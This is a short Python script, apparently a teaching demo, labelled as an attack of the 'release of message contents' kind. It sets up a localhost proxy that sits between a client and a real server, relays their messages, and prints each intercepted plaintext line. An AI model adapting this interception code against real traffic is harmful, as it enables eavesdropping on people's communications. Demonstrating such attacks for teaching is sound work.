import socket

HOST = "127.0.0.1"
LISTEN_PORT = 5000
REAL_SERVER_PORT = 5001

def attack():
    print("=== ATTACK: RELEASE OF MESSAGE CONTENTS ===")
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as proxy:
        proxy.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        proxy.bind((HOST, LISTEN_PORT))
        proxy.listen(1)
        print(f"[ATTACKER] Waiting for client on {HOST}:{LISTEN_PORT}")
        client_conn, addr = proxy.accept()

        with client_conn:
            print(f"[ATTACKER] Client connected: {addr}")
            try:
                with socket.create_connection((HOST, REAL_SERVER_PORT), timeout=10) as server_sock:
                    print(f"[ATTACKER] Connected to real server on port {REAL_SERVER_PORT}")
                    client_reader = client_conn.makefile("rb")
                    server_reader = server_sock.makefile("rb")

                    for data in client_reader:
                        message = data.decode("utf-8", errors="replace").rstrip("\r\n")
                        print(f"[ATTACKER] >>> INTERCEPTED PLAINTEXT: {message}")
                        server_sock.sendall(data)
                        response = server_reader.readline()
                        if not response:
                            break
                        client_conn.sendall(response)
            except OSError as exc:
                print(f"[ATTACKER ERROR] {exc}")

if __name__ == "__main__":
    attack()
